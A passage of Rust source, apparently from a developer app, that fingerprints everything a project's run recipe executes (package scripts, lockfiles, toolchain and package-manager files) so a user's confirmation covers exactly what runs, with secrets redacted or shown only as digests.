        if NAMES.iter().any(|n| name.contains(n)) {
            let sep = if line[at..].starts_with('=') { "=" } else { ": " };
            return format!("{}{sep}{}", &line[..at], crate::secret_scan::REDACTED);
        }
    }
    crate::secret_scan::redact_line(line, &[])
}

/// Whether a recipe's lines call a Node package manager.
fn uses_package_manager(recipe: &Recipe) -> bool {
    [recipe.setup.as_deref(), recipe.command.as_deref()].into_iter().flatten().any(|line| {
        line.split(|c: char| c.is_whitespace() || "&|;()".contains(c)).any(|w| {
            let w = w.trim_matches(['"', '\'']);
            matches!(w.rsplit('/').next().unwrap_or(w), "npm" | "pnpm" | "yarn" | "bun" | "npx")
        })
    })
}

/// What a lockfile's line says: its path, then a digest of its content, so
/// a dependency change is a change of what runs.
const DEPENDENCIES: &str = ": dependencies as of ";

/// Whether a recipe reaches a package manager: its line calls one, or it
/// reaches a package script.
pub fn reaches_package_manager(root: &Path, recipe: &Recipe) -> bool {
    uses_package_manager(recipe) || !recipe_run(root, recipe).scripts.is_empty()
}

/// The package manager's settings `recipe` reads, as lines, in every folder
/// from the workspace root down to its own, and every other package's
/// folder it shows when it fails closed ([`scope_dirs`]), each line led
/// by the folder's path: `packageManager` and the `workspaces` field, each
/// lockfile with a digest of its content (`package-lock.json: dependencies
/// as of 1a2b…`), then each settings file with its digest and its lines
/// (secrets redacted, [`config_line`]). None for a recipe that reaches no
/// package manager. The user's global settings aren't read.
pub fn recipe_reads(root: &Path, recipe: &Recipe) -> Vec<String> {
    let run = recipe_run(root, recipe);
    let mut lines = Vec::new();
    for (dir, at) in scope_dirs(root, recipe, &run) {
        let pkg = package_in(&dir);
        if let Some(pm) = pkg.as_ref().and_then(|p| p.get("packageManager")).and_then(Value::as_str) {
            lines.push(format!("{at}packageManager: {pm}"));
        }
        if let Some(workspaces) = pkg.as_ref().and_then(|p| p.get("workspaces")) {
            lines.push(format!("{at}package.json workspaces: {workspaces}"));
        }
        for lock in LOCKFILES.iter().filter(|l| std::fs::symlink_metadata(dir.join(l)).is_ok()) {
            lines.push(format!("{at}{lock}{DEPENDENCIES}{}", file_digest(&dir.join(lock))));
        }
        for config in PM_CONFIGS {
            let path = dir.join(config);
            if std::fs::symlink_metadata(&path).is_err() {
                continue;
            }
            lines.push(format!("{at}{config}: {}", file_digest(&path)));
            if let Some(text) = read_small(&path) {
                lines.extend(
                    text.lines().filter(|l| !l.trim().is_empty()).take(MAX_CONFIG_LINES).map(|l| format!("{at}{config} | {}", config_line(l))),
                );
            }
        }
        for name in HASHED_ONLY.iter().filter(|n| std::fs::symlink_metadata(dir.join(n)).is_ok()) {
            lines.push(format!("{at}{name}: {} (not shown: it can hold secrets)", file_digest(&dir.join(name))));
        }
    }
    lines
}

/// Everything that decides what a recipe does, one line each: its own
/// fields, every package script it reaches (followed through the scripts
/// they call), each project file it runs with its digest, every
/// `package.json` in scope by its whole content ([`package_lines`]), and
/// the package manager's settings
/// ([`recipe_reads`]: `packageManager`, the lockfile, `.npmrc`,
/// `.yarnrc.yml`, `.pnpmfile.cjs`…). What a confirmation is bound to: any
/// change here, a script body edited or an `.npmrc` added, is a change of
/// what runs. Settings lines are kept redacted. Reads, runs nothing.
pub fn execution_lines(root: &Path, recipe: &Recipe) -> Vec<String> {
    let port = match recipe.port {
        Some(RecipePort::Fixed(p)) => p.to_string(),
        Some(RecipePort::Named(NamedPort::Workspace)) => "workspace".to_string(),
        None => "none".to_string(),
    };
    let field = |v: Option<&str>| v.unwrap_or("none").to_string();
    let kind = serde_json::to_string(&recipe.kind).unwrap_or_default();
    let mut lines = vec![
        // The grammar that judged it: a confirmation kept under another
        // version asks again once, whatever that version followed.
        format!("grammar: {GRAMMAR_VERSION}"),
        format!("kind: {}", kind.trim_matches('"')),
        format!("setup: {}", field(recipe.setup.as_deref())),
        format!("command: {}", field(recipe.command.as_deref())),
        format!("page: {}", field(recipe.target.as_deref())),
        format!("folder: {}", recipe.cwd),
        format!("port: {port}"),
    ];
    let run = recipe_run(root, recipe);
    lines.extend(run.scripts.iter().map(|(name, body)| format!("runs the \"{name}\" script: {body}")));
    let dir = folder(root, recipe);
    lines.extend(run.files.iter().map(|f| format!("{}: {}", runs_file(f), file_digest(&dir.join(f)))));
    if run.too_deep {
        lines.push(format!("scripts nest deeper than {MAX_SCRIPT_DEPTH} levels"));
    }
    // The whole content of every package.json in scope, from the root down
    // to its folder and every one shown when it fails closed, with each
    // field and script body to show what changed: a dependency added, a
    // script edited off the chain, any byte, is a change of what may run.
    for (at_dir, at) in scope_dirs(root, recipe, &run) {
        lines.extend(package_lines(&at_dir, &at));
    }
    lines.extend(recipe_reads(root, recipe));
    lines.extend(toolchain_lines(root, recipe, &run));
    // The files compose reads variables from are bound by digest and never
    // shown: they can hold secrets.
    if run.compose {
        let at = if recipe.cwd == "." { String::new() } else { format!("{}/", recipe.cwd) };
        let files = compose::read(&dir).map(|plan| compose_secret_files(&plan)).unwrap_or_else(|_| vec![".env".to_string()]);
        for name in files.iter().filter(|name| std::fs::symlink_metadata(dir.join(name)).is_ok()) {
            lines.push(format!("{at}{name}: {} (not shown: it can hold secrets)", file_digest(&dir.join(name))));
        }
    }
    lines
}

/// The files a compose recipe's variables come from: the folder's `.env`
/// and each service's `env_file`. Pure.
fn compose_secret_files(plan: &compose::Plan) -> Vec<String> {
    let mut names = vec![".env".to_string()];
    names.extend(plan.env_files.iter().filter(|name| name.as_str() != ".env").cloned());
    names
}

/// The files a toolchain reads to decide what a fixed line (`cargo test`,
/// `go run .`, `uv run pytest`, `./mvnw test`, `dotnet run`,
/// `bin/rails server`…) builds and runs, the repo's own wrapper scripts
/// among them (`mvnw`, `gradlew`, `bin/rails`, `manage.py`: hashed whole).
const TOOLCHAIN_FILES: &[&str] = &[
    "Cargo.toml",
    "Cargo.lock",
    "build.rs",
    ".cargo/config.toml",
    ".cargo/config",
    "rust-toolchain.toml",
    "rust-toolchain",
    "go.mod",
    "go.sum",
    "go.work",
    "go.work.sum",
    "go.env",
    "pyproject.toml",
    "setup.py",
    "setup.cfg",
    "conftest.py",
    "pytest.ini",
    "tox.ini",
    "uv.lock",
    "uv.toml",
    "poetry.lock",
    "poetry.toml",
    ".python-version",
    "manage.py",
    ".flaskenv",
    // Maven and its wrapper.
    "pom.xml",
    "mvnw",
    ".mvn/maven.config",
    ".mvn/jvm.config",
    ".mvn/extensions.xml",
    ".mvn/wrapper/maven-wrapper.properties",
    ".mvn/wrapper/maven-wrapper.jar",
    ".mvn/wrapper/MavenWrapperDownloader.java",
    // Gradle and its wrapper.
    "build.gradle",
    "build.gradle.kts",
    "settings.gradle",
    "settings.gradle.kts",
    "gradle.properties",
    "gradlew",
    "gradle/wrapper/gradle-wrapper.properties",
    "gradle/wrapper/gradle-wrapper.jar",
    "gradle/libs.versions.toml",
    // .NET.
    "global.json",
    "Directory.Build.props",
    "Directory.Build.targets",
    "Directory.Build.rsp",
    "Directory.Packages.props",
    "NuGet.config",
    "NuGet.Config",
    "nuget.config",
    // Ruby and Rails.
    "Gemfile",
    "Gemfile.lock",
    ".bundle/config",
    ".ruby-version",
    "config.ru",
    "bin/rails",
    // PHP.
    "composer.json",
    "composer.lock",
];

/// Toolchain files named by a pattern, as (start, end) of the name:
/// `.NET` project and solution files, `requirements*.txt`, and every
/// compose file (`compose*.yaml`, `docker-compose*.yml`).
const TOOLCHAIN_PATTERNS: &[(&str, &str)] = &[
    ("", ".csproj"),
    ("", ".fsproj"),
    ("", ".sln"),
    ("", ".slnx"),
    ("requirements", ".txt"),
    ("compose", ".yaml"),
    ("compose", ".yml"),
    ("docker-compose", ".yaml"),
    ("docker-compose", ".yml"),
];

/// The most pattern-named toolchain files one folder contributes.
const MAX_PATTERN_FILES: usize = 40;

/// The toolchain files in `dir`, by name: each of [`TOOLCHAIN_FILES`] that
/// is there (a link counts: it is there, and can't be hashed), then the
/// entries that match [`TOOLCHAIN_PATTERNS`], sorted. Reads a folder's
/// names, runs nothing.
fn toolchain_names(dir: &Path) -> Vec<String> {
    toolchain_scan(dir).0
}

/// [`toolchain_names`], and whether more pattern-named files are there
/// than [`MAX_PATTERN_FILES`]: then some aren't hashed, and a fixed line
/// fails closed ([`recipe_run`]).
fn toolchain_scan(dir: &Path) -> (Vec<String>, bool) {
    let mut names: Vec<String> =
        TOOLCHAIN_FILES.iter().filter(|name| std::fs::symlink_metadata(dir.join(name)).is_ok()).map(|name| name.to_string()).collect();
    let mut matched: Vec<String> = std::fs::read_dir(dir)
        .map(|entries| {
            entries
                .filter_map(Result::ok)
                .filter_map(|e| e.file_name().to_str().map(str::to_string))
                .filter(|n| TOOLCHAIN_PATTERNS.iter().any(|(start, end)| n.len() >= start.len() + end.len() && n.starts_with(start) && n.ends_with(end)))
                .filter(|n| !names.contains(n))
                .collect()
        })
        .unwrap_or_default();
    matched.sort();
    let cut = matched.len() > MAX_PATTERN_FILES;
    matched.truncate(MAX_PATTERN_FILES);
    names.extend(matched);
    (names, cut)
}

/// The folders whose toolchain files decide what `recipe` runs: each from
/// the workspace root down to its own ([`config_dirs`]), then each folder
/// between its own and a project file its line names (`--project
/// src/Api/Api.csproj`: MSBuild reads `Directory.Build.*` and
/// `NuGet.config` on the way to the project). Pure but for joining paths.
fn toolchain_dirs(root: &Path, recipe: &Recipe, run: &ScriptRun) -> Vec<(PathBuf, String)> {
    let mut dirs = config_dirs(root, recipe);
    let (base, base_at) = dirs.last().cloned().unwrap_or_else(|| (root.to_path_buf(), String::new()));
    for file in &run.files {
        let parts: Vec<&str> = file.split('/').collect();
        let (mut dir, mut at) = (base.clone(), base_at.clone());
        for part in &parts[..parts.len().saturating_sub(1)] {
            dir.push(part);
            at.push_str(part);
            at.push('/');
            if !dirs.iter().any(|(_, known)| *known == at) {
                dirs.push((dir.clone(), at.clone()));
            }
        }
    }
    dirs
}

/// The first part of `path` (relative to `dir`) that is a link, if any:
/// every folder on the way, and the last part too when `whole`. Reads
/// metadata, follows nothing.
fn linked_on_the_way(dir: &Path, path: &str, whole: bool) -> Option<String> {
    let parts: Vec<&str> = path.split('/').collect();
    let checked = if whole { parts.len() } else { parts.len().saturating_sub(1) };
    let mut at = dir.to_path_buf();
    let mut shown = String::new();
    for part in &parts[..checked] {
        at.push(part);
        if !shown.is_empty() {
            shown.push('/');
        }
        shown.push_str(part);
        if std::fs::symlink_metadata(&at).is_ok_and(|m| m.file_type().is_symlink()) {
            return Some(format!("{shown} is a link"));
        }
    }
    None
}

/// Each toolchain file ([`toolchain_names`]) that exists in a folder from
/// the workspace root down to the recipe's ([`config_dirs`]), with a digest
/// of its content, whatever the recipe's command: a change to one, or a
/// new one, is a change of what a toolchain's line builds and runs. Only
/// digests: some of these hold credentials (`.bundle/config`,
/// `NuGet.config`). The source files themselves are the project's code and
/// aren't hashed. The folders on the way to a project file the line names
/// count too ([`toolchain_dirs`]). Reads, runs nothing.
fn toolchain_lines(root: &Path, recipe: &Recipe, run: &ScriptRun) -> Vec<String> {
    let mut lines = Vec::new();
    for (dir, at) in toolchain_dirs(root, recipe, run) {
        for name in toolchain_names(&dir) {
            lines.push(format!("{at}{name}: {}", file_digest(&dir.join(&name))));
        }
    }
    lines
}

/// What the app keeps when the user chooses a recipe: the hash of its
/// [`execution_lines`], and the lines themselves (settings redacted), so a
/// later change can be shown as what changed.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Confirmation {
    pub print: String,
    pub lines: Vec<String>,
}

/// The hash of `lines`. Pure.
fn hash_lines(lines: &[String]) -> String {
    use sha2::{Digest, Sha256};
    let mut hash = Sha256::new();
    for line in lines {
        hash.update(line.len().to_le_bytes());
        hash.update(line.as_bytes());
    }
    hash.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// What `recipe` runs in the workspace at `root`, as one hash
/// ([`execution_lines`]). Its label and evidence aren't part of it.
pub fn fingerprint(root: &Path, recipe: &Recipe) -> String {
    hash_lines(&execution_lines(root, recipe))
}

/// The [`Confirmation`] to keep when the user chooses `recipe`.
pub fn confirmation(root: &Path, recipe: &Recipe) -> Confirmation {
    let lines = execution_lines(root, recipe);
    Confirmation { print: hash_lines(&lines), lines }
}

/// The [`Confirmation`] the app may keep for `recipe`, or `None` when a
/// file or folder in scope is a link or odd ([`ScriptRun::links`]): such a
/// recipe is never taken as chosen.
pub fn confirmation_for(root: &Path, recipe: &Recipe) -> Option<Confirmation> {
    recipe_run(root, recipe).links.is_empty().then(|| confirmation(root, recipe))
}

/// What start and save say when the project changed since the report.
pub const CHANGED_SINCE: &str = "The project changed since you looked; review it again.";

/// Whether `recipe` is still what the report showed: its [`Recipe::print`]
/// is the [`fingerprint`] of what it runs now. Start and save refuse
/// otherwise, so what runs or is remembered is what the dialog showed.
/// Reads, runs nothing.
pub fn check_print(root: &Path, recipe: &Recipe) -> Result<(), String> {
    match &recipe.print {
        Some(print) if *print == fingerprint(root, recipe) => Ok(()),
        _ => Err(CHANGED_SINCE.to_string()),
    }
}

/// What save keeps for `recipe`, computed once: its [`Confirmation`], whose
/// print must be the one the report showed ([`Recipe::print`], else
/// [`CHANGED_SINCE`]), or `None` when a file or folder in scope is a link
/// or odd (never kept as chosen). Reads, runs nothing.
pub fn confirm_shown(root: &Path, recipe: &Recipe) -> Result<Option<Confirmation>, String> {
    let kept = confirmation(root, recipe);
    if recipe.print.as_deref() != Some(kept.print.as_str()) {
        return Err(CHANGED_SINCE.to_string());
    }
    Ok(recipe_run(root, recipe).links.is_empty().then_some(kept))
}

/// What changed between the lines confirmed and the lines now: `- ` for a
/// line gone, `+ ` for a line new, at most 40. Pure.
pub fn changed_lines(was: &[String], now: &[String]) -> Vec<String> {
    let gone = was.iter().filter(|l| !now.contains(l)).map(|l| format!("- {l}"));
    let new = now.iter().filter(|l| !was.contains(l)).map(|l| format!("+ {l}"));
    gone.chain(new).take(40).collect()
}

/// What the "Open it" dialog reads: the recipe the user chose here (the
/// confirmation the app keeps matches `.octopush/run.json` and everything
/// it runs), else the repo's `run.json` as a suggestion, with what changed
/// since it was chosen, or why it can't be read; the inferred recipes; the
/// workspace's ports; a preview it serves now; and the conversation's
/// posture. Every recipe carries what it runs besides its line
/// (`also_runs`), whether that is project code, and the package manager's
/// settings it reads.
#[derive(Clone, Debug, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Report {
    pub saved: Option<Recipe>,
    pub suggested: Option<Recipe>,
    /// For a suggestion the user had chosen before: what changed since.
    pub changed: Vec<String>,
    /// The user chose it, but what it runs can't be fully resolved, so it
    /// is never taken as saved: it asks every time.
    pub chosen_unresolved: bool,
    pub saved_error: Option<String>,
    pub inferred: Vec<Recipe>,
    pub ports: Option<crate::workspace_ports::PortBlock>,
    pub preview: Option<PreviewView>,
    pub posture: Option<PostureView>,
    /// The recipe the project's template promised (#1320), when the tree as
    /// built runs it that way ([`with_expected`]). Never chosen: only the
    /// user's yes saves it, as for any recipe.
    pub expected: Option<Recipe>,
    /// Why the template's recipe isn't offered, in one line, when it isn't.
    pub expected_mismatch: Option<String>,
    /// The template the project was made from, when it was (#1320): what the
    /// result card's "Ends with" names, kept or not.
    pub template: Option<TemplateView>,
}

/// The template a project was made from, as the result card names it.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct TemplateView {
    pub id: String,
    pub name: String,
    /// The template's own "ends with" line, when this build still bundles it.
    pub ends_with: Option<String>,
    /// The kind of recipe it promised, so a card can tell "something else
    /// was built" from "the same kind, not where it was promised".
    pub kind: RecipeKind,
}

/// `recipe` with what it runs besides its line: every package script it
/// reaches (`name: body`) and every project file (`runs <file>`), whether
/// that is project code, and the package manager's settings it reads.
fn with_scripts(root: &Path, mut recipe: Recipe) -> Recipe {
    // "Nothing Octopush can run yet" runs nothing: nothing to check or show.
    if recipe.kind == RecipeKind::Unknown {
        return recipe;
    }
    let run = recipe_run(root, &recipe);
    recipe.also_runs = run
        .scripts
        .iter()
        .map(|(name, body)| format!("{name}: {body}"))
        .chain(run.files.iter().map(|f| runs_file(f)))
        .chain(run.unfollowed.iter().map(|(name, why)| match name.as_str() {
            "" => format!("can't follow its line: it runs {why}"),
            name => format!("can't follow \"{name}\": it runs {why}"),
        }))
        .chain(run.pm_config.iter().map(|file| format!("can't follow its package manager: {file} has settings that can change what runs or where")))
        .chain(run.compose.then(|| compose::read(&folder(root, &recipe)).map(|plan| compose::shown(&plan)).unwrap_or_default()).into_iter().flatten())
        .chain(run.links.iter().map(|odd| format!("not run: {odd}")))
        .chain(run.hidden.iter().map(|hidden| format!("can't show it plainly: {hidden}")))
        .chain(run.every.then(|| "so every script of every package.json in the workspace is listed above and checked".to_string()))
        .collect();
    recipe.runs_project_code = run.runs_project_code();
    recipe.downloads = run.downloads.iter().map(|what| what.to_string()).collect();
    recipe.reads = recipe_reads(root, &recipe);
    recipe.uses_package_manager = reaches_package_manager(root, &recipe);
    recipe.print = Some(fingerprint(root, &recipe));
    recipe
}

/// The [`Report`] for the workspace at `root`. `confirmed` is what the app
/// keeps for the recipe the user chose here (a [`Confirmation`] as JSON):
/// only a `run.json` whose [`fingerprint`] matches it is the saved recipe;
/// any other is a suggestion of the repo's, never taken as chosen, and when
/// the user had chosen it before, `changed` says what changed. Reads files,
/// runs nothing.
pub fn report(
    root: &Path,
    workspace_id: &str,
    ports: Option<crate::workspace_ports::PortBlock>,
    posture: Option<Posture>,
    confirmed: Option<&str>,
) -> Report {
    let (file, saved_error) = match load_saved(root) {
        Ok(file) => (file, None),
        Err(e) => (None, Some(e)),
    };
    let kept: Option<Confirmation> = confirmed.and_then(|c| serde_json::from_str(c).ok());
    let mut changed = Vec::new();
    let mut chosen_unresolved = false;
    let (saved, suggested) = match file {
        Some(mut r) => {
            let now = confirmation(root, &r);
            let matches = kept.as_ref().is_some_and(|k| k.print == now.print);
            // What can't be resolved is never saved: it asks every time.
            let resolved = recipe_run(root, &r).resolved();
            chosen_unresolved = matches && !resolved;
            if matches && resolved {
                r.evidence.push(SAVED_EVIDENCE.to_string());
                (Some(with_scripts(root, r)), None)
            } else {
                if let Some(k) = &kept {
                    changed = changed_lines(&k.lines, &now.lines);
                    // A lockfile or a dependency field that changed says so
                    // first, in words.
                    let mut locks: Vec<String> = Vec::new();
                    for line in &changed {
                        let line = line.strip_prefix("+ ").or_else(|| line.strip_prefix("- ")).unwrap_or(line.as_str());
                        if let Some((path, _)) = line.split_once(DEPENDENCIES) {
                            if !locks.iter().any(|l| l == path) {
                                locks.push(path.to_string());
                            }
                        }
                    }
                    if !locks.is_empty() {
                        changed.insert(0, format!("dependencies changed ({})", locks.join(", ")));
                    }
                }
                r.evidence.push(if chosen_unresolved { CHOSEN_UNRESOLVED_EVIDENCE } else { SUGGESTED_EVIDENCE }.to_string());
                (None, Some(with_scripts(root, r)))
            }
        }
        None => (None, None),
    };
    let sandboxed = posture.as_ref().is_some_and(|p| p.sandboxed || p.mode == crate::permissions::Mode::Plan);
    let ships_nothing = posture.as_ref().is_some_and(|p| p.ships_nothing);
    let contained = |recipe: Recipe| with_containers(root, recipe, ports, sandboxed, ships_nothing);
    Report {
        saved: saved.map(contained),
        suggested: suggested.map(contained),
        changed,
        chosen_unresolved,
        saved_error,
        inferred: infer(root).into_iter().map(|r| contained(with_scripts(root, r))).collect(),
        ports,
        preview: preview::serving(workspace_id).map(|s| PreviewView { url: s.url, port: s.port }),
        posture: posture.as_ref().map(PostureView::of),
        expected: None,
        expected_mismatch: None,
        template: None,
    }
}

/// What Octopush sets in a dev recipe's environment besides `PORT` and the
/// workspace's own variables, for a server that takes its port in no flag:
/// Spring Boot reads `SERVER_PORT` as `server.port` and `SERVER_ADDRESS`
/// as `server.address` (without it, it binds every interface), and ASP.NET
/// Core listens on `ASPNETCORE_URLS`. Both on loopback. Pure.
pub fn port_env(recipe: &Recipe, port: u16) -> Vec<(String, String)> {
    let command = recipe.command.as_deref().unwrap_or("");
    let words: Vec<&str> = command.split_whitespace().collect();
    if words.iter().any(|w| matches!(*w, "spring-boot:run" | "bootRun")) {
        return vec![("SERVER_PORT".to_string(), port.to_string()), ("SERVER_ADDRESS".to_string(), "127.0.0.1".to_string())];
    }
    if words.first() == Some(&"dotnet") {
        return vec![("ASPNETCORE_URLS".to_string(), format!("http://127.0.0.1:{port}"))];
    }
    Vec::new()
}

/// Why Octopush sandboxes can't hold a container.
const CONTAINERS_UNCONFINED: &str =
    "Docker runs its containers outside the sandbox, so a sandboxed mission or a Plan only conversation doesn't start them";

/// Why a compose recipe isn't run here, or `None` (also for a recipe that
/// is no compose one): its conversation is sandboxed, which a container
/// escapes, or a port it publishes falls outside the workspace's block
/// ([`compose::outside_block`]). A compose file that can't be read was
/// refused before ([`recipe_run`]). Reads, runs nothing.
pub fn containers_refusal(root: &Path, recipe: &Recipe, run: &ScriptRun, ports: Option<crate::workspace_ports::PortBlock>, sandboxed: bool) -> Option<String> {
    if !run.compose {
        return None;
    }
    if sandboxed {
        return Some(CONTAINERS_UNCONFINED.to_string());
    }
    let block = ports.map(|b| (b.base, b.base.saturating_add(b.count.saturating_sub(1))));
    compose::read(&folder(root, recipe)).ok().and_then(|plan| compose::outside_block(&plan, block))
}

/// A compose recipe with what the workspace and the conversation add to
/// its confirm step: why it isn't run here ([`containers_refusal`]), and,
/// in a mission that ships nothing, that its containers run outside the
/// mission's barrier, so running it is the user's own confirmation. Any
/// other recipe comes back as it is.
fn with_containers(root: &Path, mut recipe: Recipe, ports: Option<crate::workspace_ports::PortBlock>, sandboxed: bool, ships_nothing: bool) -> Recipe {
    let run = recipe_run(root, &recipe);
    if !run.compose {
        return recipe;
    }
    if let Some(why) = containers_refusal(root, &recipe, &run, ports, sandboxed) {
        recipe.also_runs.push(format!("not run: {why}"));
    }
    if ships_nothing {
        recipe.also_runs.push("its containers run outside this mission's ship-nothing barrier: Octopush starts them only on your yes here".to_string());
    }
    recipe
}

// ─── A template's promise (#1320) ───────────────────────────────────

/// Where the app keeps, per workspace, the recipe its project's template
/// promised (`app_meta`, outside the repo). `create_project` writes it.
pub const EXPECTED_KEY_PREFIX: &str = "template_recipe:";

/// The key under which the app keeps `workspace_id`'s promised recipe.
pub fn expected_key(workspace_id: &str) -> String {
    format!("{EXPECTED_KEY_PREFIX}{workspace_id}")
}

/// How the template a workspace's project came from ends (`a page you can
/// open`), read from what the app keeps under [`expected_key`] (#1318: the
/// First build's promise in the run header). `None` without a template, or
/// when the row or the template can't be read.
pub fn promised_ends_with(row: &str) -> Option<String> {
    let promised: serde_json::Value = serde_json::from_str(row).ok()?;
    crate::project_template::ends_with_of(promised.get("template")?.as_str()?)
}

/// A recipe a project's template promised, as the app keeps it: the
/// template's id and name, and the variant's recipe in the `run.json`
/// schema. It is never a choice: the report offers it only when the tree
/// as built runs it that way ([`expected`]).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Promised {
    pub template: String,
    pub name: String,
    pub recipe: RunFile,
}

/// What a template expected, in a few words: "a static page, index.html
/// at the workspace root", "a local server started with npm run dev". Pure.
fn promise_words(recipe: &Recipe) -> String {
    let command = recipe.command.as_deref().unwrap_or("");
    match recipe.kind {
        RecipeKind::Static => format!("a static page, {} {}", recipe.target.as_deref().unwrap_or(""), place(&recipe.cwd)),
        RecipeKind::WebDev => format!("a local server started with {command}"),
        RecipeKind::Cli => format!("a program run with {command}"),
        RecipeKind::Tests => format!("tests run with {command}"),
        RecipeKind::Unknown => "something to run".to_string(),
    }
}

/// What a template's recipe needs that the tree at `root` lacks, or `None`:
/// its folder; a static page's file, served as it is (no package.json that
/// builds it); the `package.json` and the script a package manager call
/// names; a toolchain's manifest (`Cargo.toml`, `go.mod`, `main.go`,
/// `pyproject.toml`); and no dependencies, since a template promised none
/// and its recipe installs nothing. Reads files, runs nothing.
fn missing_for_promise(root: &Path, recipe: &Recipe) -> Option<String> {
    let dir = folder(root, recipe);
    let at = |name: &str| if recipe.cwd == "." { name.to_string() } else { format!("{}/{name}", recipe.cwd) };
    if recipe.cwd != "." && !is_dir(&dir) {
        return Some(format!("there is no {} folder", recipe.cwd));
    }
    let pkg = package_in(&dir);
    if recipe.kind == RecipeKind::Static {
        let target = recipe.target.as_deref().unwrap_or("");
        if !is_file(&dir.join(target)) {
            return Some(format!("there is no {}", at(target)));
        }
        if pkg.as_ref().is_some_and(node_tooling) {
            return Some(format!("{} has scripts or a framework that build it, so the page isn't served as it is", at("package.json")));
        }
        return None;
    }
    let command = recipe.command.as_deref().unwrap_or("");
    let mut node = false;
    let mut cargo = false;
    let mut go = false;
    for part in command.split("&&") {
        let words: Vec<&str> = part.split_whitespace().collect();
        let manifest = match words.as_slice() {
            ["npm" | "pnpm" | "yarn", rest @ ..] => {
                node = true;
                let Some(pkg) = pkg.as_ref() else { return Some(format!("there is no {}", at("package.json"))) };
                let script = match rest {
                    ["run", script, ..] => Some(*script),
                    [script @ ("test" | "start"), ..] => Some(*script),
                    _ => None,
                };
                if let Some(script) = script.filter(|s| node_script(pkg, s).is_none()) {
                    return Some(format!("{} has no \"{script}\" script", at("package.json")));
                }
                None
            }
            ["node" | "tsx", ..] => {
                node = true;
                None
            }
            ["cargo", ..] => {
                cargo = true;
                Some("Cargo.toml")
            }
            ["go", "run", "main.go", ..] => {
                go = true;
                Some("main.go")
            }
            ["go", ..] => {
                go = true;
                Some("go.mod")
            }
            ["uv" | "poetry", ..] => Some("pyproject.toml"),
            _ => None,
        };
        if let Some(name) = manifest.filter(|name| !is_file(&dir.join(name))) {
            return Some(format!("there is no {}", at(name)));
        }
    }
    // A template promised no dependencies and no downloads, and its recipe
    // installs nothing: whatever its toolchain would fetch first is a mismatch.
    let list = |names: &[String]| names.iter().take(5).map(|n| shown_name(n)).collect::<Vec<_>>().join(", ");
    if node {
        let declared: Vec<String> = pkg.as_ref().map(|p| node_deps(p).into_iter().map(str::to_string).collect()).unwrap_or_default();
        if !declared.is_empty() {
            return Some(format!("{} declares dependencies ({}), and the template promised none", at("package.json"), list(&declared)));
        }
    }
    if cargo {
        let manifest = read_small(&dir.join("Cargo.toml")).and_then(|t| t.parse::<toml::Table>().ok()).unwrap_or_default();
        if let Some((what, names)) = cargo_declared(&manifest).into_iter().next() {
            return Some(format!("{} declares {what} ({}), and the template promised none", at("Cargo.toml"), list(&names)));
        }
        // rustup reads a pinned toolchain from the folder it runs in and every
        // folder above it, and fetches it when it isn't installed.
        for (folder_at, rel) in config_dirs(root, recipe) {
            for name in RUST_TOOLCHAIN_FILES {
                if std::fs::symlink_metadata(folder_at.join(name)).is_ok() {
                    return Some(format!("{rel}{name} pins a Rust toolchain, which rustup may download, and the template promised no downloads"));
                }
            }
        }
    }
    if go {
        let gomod = read_small(&dir.join("go.mod")).unwrap_or_default();
        let directive = |line: &str, name: &str| line.split_whitespace().next() == Some(name);
        if let Some(line) = gomod.lines().find(|l| directive(*l, "toolchain")) {
            let version = shown_name(line.split_whitespace().nth(1).unwrap_or(""));
            return Some(format!("{} names a toolchain ({version}), which Go may download, and the template promised no downloads", at("go.mod")));
        }
        // Go reads a go.work from the folder it runs in and every folder
        // above it, and its toolchain line fetches the same way.
        for (folder_at, rel) in config_dirs(root, recipe) {
            let gowork = read_small(&folder_at.join("go.work")).unwrap_or_default();
            if let Some(line) = gowork.lines().find(|l| directive(*l, "toolchain")) {
                let version = shown_name(line.split_whitespace().nth(1).unwrap_or(""));
                return Some(format!("{rel}go.work names a toolchain ({version}), which Go may download, and the template promised no downloads"));
            }
        }
        if gomod.lines().any(|l| l.trim().starts_with("require")) {
            return Some(format!("{} requires modules, and the template promised none", at("go.mod")));
        }
    }
    None
}

/// The files rustup reads a pinned toolchain from.
const RUST_TOOLCHAIN_FILES: [&str; 2] = ["rust-toolchain", "rust-toolchain.toml"];

/// Each kind of dependency table a `Cargo.toml` may hold, and what the
/// mismatch line calls it (the underscore spellings are Cargo's older ones).
const CARGO_DEPENDENCY_TABLES: &[(&str, &str)] = &[
    ("dependencies", "dependencies"),
    ("build-dependencies", "build dependencies"),
    ("build_dependencies", "build dependencies"),
    ("dev-dependencies", "dev dependencies"),
    ("dev_dependencies", "dev dependencies"),
];

/// The crates `manifest` (a `Cargo.toml`) declares, which `cargo run`
/// resolves and so fetches, dev and build ones included: per kind of table
/// at the top, then every `[target.<cfg>.*dependencies]` as `<crate> for
/// <cfg>`, each kind once, in that order. Pure.
fn cargo_declared(manifest: &toml::Table) -> Vec<(&'static str, Vec<String>)> {
    let names = |table: Option<&toml::Value>| -> Vec<String> { table.and_then(toml::Value::as_table).map(|t| t.keys().cloned().collect()).unwrap_or_default() };
    let mut out: Vec<(&'static str, Vec<String>)> = Vec::new();
    let mut add = |what: &'static str, found: Vec<String>| {
        if found.is_empty() {
            return;
        }
        match out.iter_mut().find(|(w, _)| *w == what) {
            Some((_, list)) => list.extend(found),
            None => out.push((what, found)),
        }
    };
    for (key, what) in CARGO_DEPENDENCY_TABLES {
        add(*what, names(manifest.get(*key)));
    }
    if let Some(targets) = manifest.get("target").and_then(toml::Value::as_table) {
        for (target, spec) in targets {
            for (key, _) in CARGO_DEPENDENCY_TABLES {
                let found = names(spec.as_table().and_then(|t| t.get(*key)));
                add("target dependencies", found.into_iter().map(|n| format!("{n} for {target}")).collect());
            }
        }
    }
    out
}

/// A name read from a manifest, as a mismatch line shows it: printable
/// ASCII only, at most 60 characters. Pure.
fn shown_name(name: &str) -> String {
    name.chars().filter(|c| c.is_ascii_graphic() || *c == ' ').take(60).collect()
}

/// Why `run` isn't resolved, in words for the template's line. Pure.
fn unresolved_words(run: &ScriptRun) -> String {
    if let Some((name, why)) = run.unfollowed.first() {
        return match name.as_str() {
            "" => format!("its line runs {why}"),
            name => format!("its \"{name}\" script runs {why}"),
        };
    }
